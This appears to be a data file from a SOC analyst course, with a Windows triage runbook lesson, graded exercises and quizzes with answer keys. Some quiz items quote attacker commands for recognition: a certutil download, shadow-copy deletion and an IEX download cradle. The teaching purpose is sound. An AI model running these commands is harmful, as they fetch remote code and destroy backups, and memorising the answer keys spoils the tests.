      done: ["Exercise submitted and decoded in CyberChef", "You can recognise IEX, download cradles and four obfuscation tricks", "You decoded inside a VM, never on your host"] },
  ];

  // ---------------- 3.8 Building a Windows triage runbook
  L["c3.8"] = [
    { id: "c3-8-a", t: "Building and testing your Windows triage runbook", mins: 90,
      obj: ["Write a runbook that a stranger could follow to triage a Windows host", "Collect in the right order (volatile first)", "Test it against a host you did not prepare and record what it missed"],
      body: `
<h4>Structure (mirror your Linux runbook from C2)</h4>
<ol><li><b>Trigger and scope</b> — what alert brings you here, which host, what you may and may not touch.</li>
<li><b>Collect, volatile first</b> — processes and connections disappear; logs stay (unless rolled).</li>
<li><b>Interpret</b> — for each output, what normal looks like and what would make you stop and escalate.</li>
<li><b>Persistence sweep</b> — every autostart location from 3.1.</li>
<li><b>Logons</b> — who logged on, from where, how.</li>
<li><b>Escalation criteria</b> — explicit.</li>
<li><b>Limits</b> — what this runbook cannot see.</li></ol>
<pre class="log"># 1 Processes with parent and command line
Get-CimInstance Win32_Process | Select ProcessId,ParentProcessId,Name,CommandLine,CreationDate
# 2 Network connections with owning process
Get-NetTCPConnection -State Established,Listen | Select LocalAddress,LocalPort,RemoteAddress,RemotePort,State,
  @{n='Proc';e={(Get-Process -Id $_.OwningProcess -EA 0).Name}}
# 3 Sessions
quser ; Get-SmbSession
# 4 Persistence
Get-CimInstance Win32_Service | ? { $_.PathName -notmatch 'System32|Program Files' } | Select Name,PathName,StartName
Get-ScheduledTask | ? { $_.TaskPath -notlike '\\Microsoft\\*' -or $_.Date -gt (Get-Date).AddDays(-7) } |
  Select TaskPath,TaskName,@{n='Action';e={$_.Actions.Execute + ' ' + $_.Actions.Arguments}}
Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run, HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
Get-LocalGroupMember Administrators
# 5 Events (last 48 h): 4624/4625, 4672, 4688, 4698, 4720, 4732, 7045, 1102, 104, 4104</pre>
<h4>Escalate when (examples to adapt)</h4>
<ul><li>Any successful logon following a brute force or spray.</li><li>New service, task or Run key with a script interpreter or a user-writable path.</li><li>New local admin or privileged-group change not tied to a change ticket.</li><li>Office, browser or server process spawning a shell; any LOLBin downloading.</li><li>Log cleared (1102/104), lsass access, shadow-copy deletion.</li></ul>
<div class="callout">The runbook is not finished when it is written. It is finished when you have run it against a host <b>someone else</b> compromised (the supplied EVTX sets, a CTF image) and fixed what it missed. Keep a CHANGELOG — it is the part of portfolio project 1 that proves the testing happened.</div>`,
      res: ["getWinEvent", "autoruns", "cubed"],
      practice: `<ol><li>Write <code>windows-triage.md</code> using the structure above, in your own words, with your queries.ps1 from 3.7.</li><li>Run it against your own VM after the course lab (brute force + encoded PowerShell + scheduled task). Note every step that failed or was unclear.</li><li>Revise, and add a CHANGELOG entry. Commit both to the <code>soc-host-triage-runbooks</code> repository (portfolio project 1).</li></ol>`,
      ex: { type: "text", prompt: "Write the 'Limits' section of your runbook: at least four things this PowerShell-and-event-log runbook cannot see or could get wrong.",
        keys: [["memory|in-memory|fileless|inject", "in-memory or injected code"], ["roll|size|retention|overwrit|cleared|1102", "rolled-over or cleared logs"], ["audit|policy|not enabled|4688|command line|sysmon", "events that were never enabled"], ["rootkit|tamper|lie|trust|compromised host", "a compromised host can lie to the tools"], ["network|other host|lateral|dc|domain", "activity on other hosts or the DC"], ["time|timezone|utc|clock", "time zone or clock issues"]],
        model: "Example: (1) It reads what the host reports — a rootkit or tampered host can hide processes, connections and events. (2) Logs only go back as far as their size allows; 1102/104 mean they were cleared and the gap is unknowable from here. (3) Events never audited (4688 command line, 4698, script blocks, Sysmon) cannot be found — absence is not evidence. (4) Fileless and injected code may not appear as a process or file. (5) It sees one host: logons on the DC, other servers or cloud services need the SIEM. (6) Times in Event Viewer are local; event data and SIEMs are UTC — mixing them breaks timelines." },
      done: ["Exercise submitted", "windows-triage.md written and committed", "Runbook tested against a host you did not prepare, with a CHANGELOG entry"] },
  ];

  // ---------------- checkpoints
  Q["c3.1"] = [
    { q: "What is the only legitimate parent of <code>svchost.exe</code>?", o: ["explorer.exe", "services.exe", "wininit.exe", "lsass.exe"], a: 1, why: "svchost instances are started by the Service Control Manager, services.exe." },
    { q: "You see two <code>lsass.exe</code> processes, one in <code>C:\\Windows\\System32</code> and one in <code>C:\\ProgramData</code>. What is it?", o: ["Normal on servers", "A disguised malicious process — there is exactly one lsass, in System32", "A Windows update in progress", "Normal for domain controllers"], a: 1, why: "There is exactly one lsass.exe, child of wininit, in System32." },
    { q: "Which event records a new service being installed?", o: ["Security 4698", "System 7045", "Security 4720", "Sysmon 13"], a: 1, why: "7045 (System) — service installed. 4698 is a task, 4720 a user, Sysmon 13 a registry value." },
    { q: "Why does <code>explorer.exe</code> usually show a parent PID that no longer exists?", o: ["Because it was injected", "Because userinit.exe starts it and then exits", "Because it is a service", "Because the PID was reused"], a: 1, why: "userinit launches explorer and exits — normal." },
    { q: "Which of these is the weakest indicator of malice on its own?", o: ["A new scheduled task", "WINWORD.EXE spawning powershell.exe", "svchost.exe running from C:\\Users\\Public", "A service whose binary is powershell -enc …"], a: 0, why: "Legitimate software creates scheduled tasks constantly; context decides. The others are strong signals." },
  ];
  Q["c3.2"] = [
    { q: "Where do Windows event log files live?", o: ["C:\\Windows\\Logs\\Events", "C:\\Windows\\System32\\winevt\\Logs", "C:\\ProgramData\\EventLog", "HKLM\\SYSTEM\\EventLog"], a: 1, why: "C:\\Windows\\System32\\winevt\\Logs\\*.evtx." },
    { q: "A 4688 has an empty CommandLine field. Most likely cause?", o: ["The attacker cleared it", "The 'include command line in process creation events' policy is off", "The process crashed", "It was a 32-bit process"], a: 1, why: "Command-line capture is a separate policy setting, off by default." },
    { q: "Which event means the Security log was cleared?", o: ["104", "1102", "4719", "7036"], a: 1, why: "1102 Security log cleared; 104 is the System log equivalent." },
    { q: "Which Sysmon event shows which process connected to an IP and port?", o: ["1", "3", "11", "22"], a: 1, why: "Sysmon 3, network connection. 22 is the DNS query." },
    { q: "Why use ProcessGuid rather than ProcessId to link Sysmon events?", o: ["It is shorter", "Process IDs are reused; the GUID is unique to one process instance", "Event Viewer cannot show PIDs", "PIDs are hex"], a: 1, why: "PIDs recycle quickly on busy hosts; GUIDs do not." },
  ];
  Q["c3.3"] = [
    { q: "Logon type 10 means…", o: ["Network logon (SMB)", "Remote interactive (RDP)", "Service logon", "Cached interactive"], a: 1, why: "Type 10 = RemoteInteractive = RDP." },
    { q: "4625 SubStatus <code>0xC0000064</code> means…", o: ["Bad password", "User name does not exist", "Account locked out", "Password expired"], a: 1, why: "0xC0000064 = no such user; 0xC000006A = bad password." },
    { q: "Which event records someone using explicit credentials, e.g. <code>runas</code> or PsExec with -u?", o: ["4672", "4648", "4634", "4776"], a: 1, why: "4648 — logon attempted using explicit credentials." },
    { q: "A domain password spray seen on the DC mostly appears as…", o: ["4625 on the DC", "4771 with failure code 0x18 (or 4776 for NTLM)", "4769 with RC4", "4740 only"], a: 1, why: "Kerberos pre-auth failures (4771 0x18) for many accounts; NTLM attempts show as 4776." },
    { q: "Accessing a share by IP address (\\\\10.20.0.31\\share) rather than by name usually authenticates with…", o: ["Kerberos", "NTLM", "LDAP", "RADIUS"], a: 1, why: "Kerberos needs a service name (SPN); by IP Windows falls back to NTLM." },
  ];
  Q["c3.4"] = [
    { q: "What does Sysmon 1's <code>OriginalFileName</code> help you catch?", o: ["Deleted files", "Renamed binaries (e.g. psexec renamed to notepad.exe)", "Network beacons", "Registry persistence"], a: 1, why: "It is the name compiled into the binary, so renaming the file does not change it." },
    { q: "<code>certutil -urlcache -split -f http://… C:\\Users\\Public\\u.exe</code> is…", o: ["Certificate renewal", "A LOLBin download", "Windows Update", "A DNS lookup"], a: 1, why: "certutil abused to download a file." },
    { q: "<code>vssadmin delete shadows /all /quiet</code> most strongly suggests…", o: ["Disk cleanup", "Imminent ransomware encryption", "Backup software rotation", "A Windows upgrade"], a: 1, why: "Destroying shadow copies is a standard pre-encryption step." },
    { q: "Which event shows the decoded content of an encoded PowerShell command?", o: ["4688", "4104", "400", "7045"], a: 1, why: "Script block logging (4104) records the code as compiled." },
    { q: "On a target host, <code>WmiPrvSE.exe</code> as the parent of <code>powershell.exe</code> indicates…", o: ["Execution via WMI (local or remote)", "An RDP session", "A scheduled task", "A Windows update"], a: 0, why: "WMI process creation runs children under WmiPrvSE.exe." },
  ];
  Q["c3.5"] = [
    { q: "Many accounts, one or two attempts each, from one source, paced over an hour: this is…", o: ["Brute force", "Password spray", "Benign user errors", "Kerberoasting"], a: 1, why: "Spray = many accounts, few attempts each, to avoid lockout." },
    { q: "After a burst of 4625s, what is the single most important thing to look for?", o: ["The 4740 lockout", "A 4624 for a targeted account from the same source", "The firewall logs", "4634 logoffs"], a: 1, why: "A success after failures turns 'attempt' into 'compromise'." },
    { q: "A 7045 with a random 8-letter name, binary in %systemroot%, right after an admin type 3 logon from a workstation, suggests…", o: ["Windows Update", "PsExec/Impacket-style remote service execution", "RDP", "Kerberoasting"], a: 1, why: "Remote service creation over SMB; Impacket uses random names." },
    { q: "TerminalServices-RemoteConnectionManager event 1149 on the destination indicates…", o: ["An RDP connection authenticated", "A service installed", "A scheduled task ran", "WMI persistence"], a: 0, why: "1149 records successful RDP network authentication." },
    { q: "Persistence events (4720, 4698) on a server show the creator as <code>SERVER01$</code>. What does that tell you?", o: ["A computer account was hacked", "The actions ran as SYSTEM — e.g. via a service the attacker installed; link by time, not username", "It is benign", "The DC created them"], a: 1, why: "SYSTEM actions are attributed to the machine account; find the session that caused them." },
  ];
  Q["c3.6"] = [
    { q: "Kerberoasting shows on the DC as…", o: ["Many 4771 0x18", "A burst of 4769 for many service names, often RC4 (0x17)", "4662 with replication GUIDs", "4720 events"], a: 1, why: "Service ticket requests for many SPNs, RC4 forced." },
    { q: "DCSync is recognised by…", o: ["4769 RC4", "4662 with directory replication rights by a non-DC account or host", "4625 bursts", "7045 on the DC"], a: 1, why: "Replication requests from something that is not a domain controller." },
    { q: "Which event shows a member added to a global security group such as Domain Admins?", o: ["4720", "4728", "4624", "4698"], a: 1, why: "4728 (global), 4732 (local), 4756 (universal)." },
    { q: "Who should reset krbtgt after a suspected golden ticket?", o: ["The L1 analyst immediately", "Tier 2/3 and the AD team, under change control", "The user", "Nobody — it cannot be reset"], a: 1, why: "L1 recognises and escalates; krbtgt resets are planned, privileged work." },
  ];
  Q["c3.7"] = [
    { q: "Why prefer <code>-FilterHashtable</code> to <code>Get-WinEvent | Where-Object</code>?", o: ["It returns more fields", "It filters inside the event log service instead of reading every event first", "It decodes base64", "It works without admin rights"], a: 1, why: "Server-side filtering is dramatically faster on large logs." },
    { q: "<code>-enc</code> takes base64 of which encoding?", o: ["UTF-8", "UTF-16LE", "ASCII", "Latin-1"], a: 1, why: "PowerShell's EncodedCommand is base64 of UTF-16LE (Unicode) text." },
    { q: "<code>IEX (New-Object Net.WebClient).DownloadString('http://x/a')</code> does what?", o: ["Downloads a file to disk", "Downloads text and runs it in memory as PowerShell", "Uploads data", "Checks connectivity"], a: 1, why: "DownloadString returns text; IEX executes it." },
    { q: "<code>(\"{1}{0}\" -f 'EX','I')</code> evaluates to…", o: ["EXI", "IEX", "{1}{0}", "EX I"], a: 1, why: "{1} takes the second argument ('I') and {0} the first ('EX'), giving 'IEX'." },
    { q: "Which parameter reads an exported .evtx file?", o: ["-LogName", "-Path (or Path= in a hashtable)", "-File", "-Source"], a: 1, why: "-Path or Path key in -FilterHashtable." },
  ];
  Q["c3.8"] = [
    { q: "Why collect processes and network connections before reading logs?", o: ["They are easier", "They are volatile and disappear; logs persist (unless rolled)", "Logs need admin rights", "Policy requires it"], a: 1, why: "Volatile first." },
    { q: "When is a runbook 'finished'?", o: ["When it is written", "When it has been tested against a host someone else compromised and revised", "When it is long", "When it covers every event ID"], a: 1, why: "Testing against unfamiliar material is what proves it works." },
    { q: "Which belongs in the runbook's escalation criteria?", o: ["Any 4624", "A new service whose binary is a script interpreter or lives in a user-writable path", "Any svchost.exe", "Any DNS query"], a: 1, why: "Specific, observable triggers — not every event." },
    { q: "What does the CHANGELOG in the runbook repository prove?", o: ["That Git works", "That the runbook was tested and improved, not just written", "Nothing", "Licence compliance"], a: 1, why: "It documents what testing changed." },
  ];
})(window.SOC);
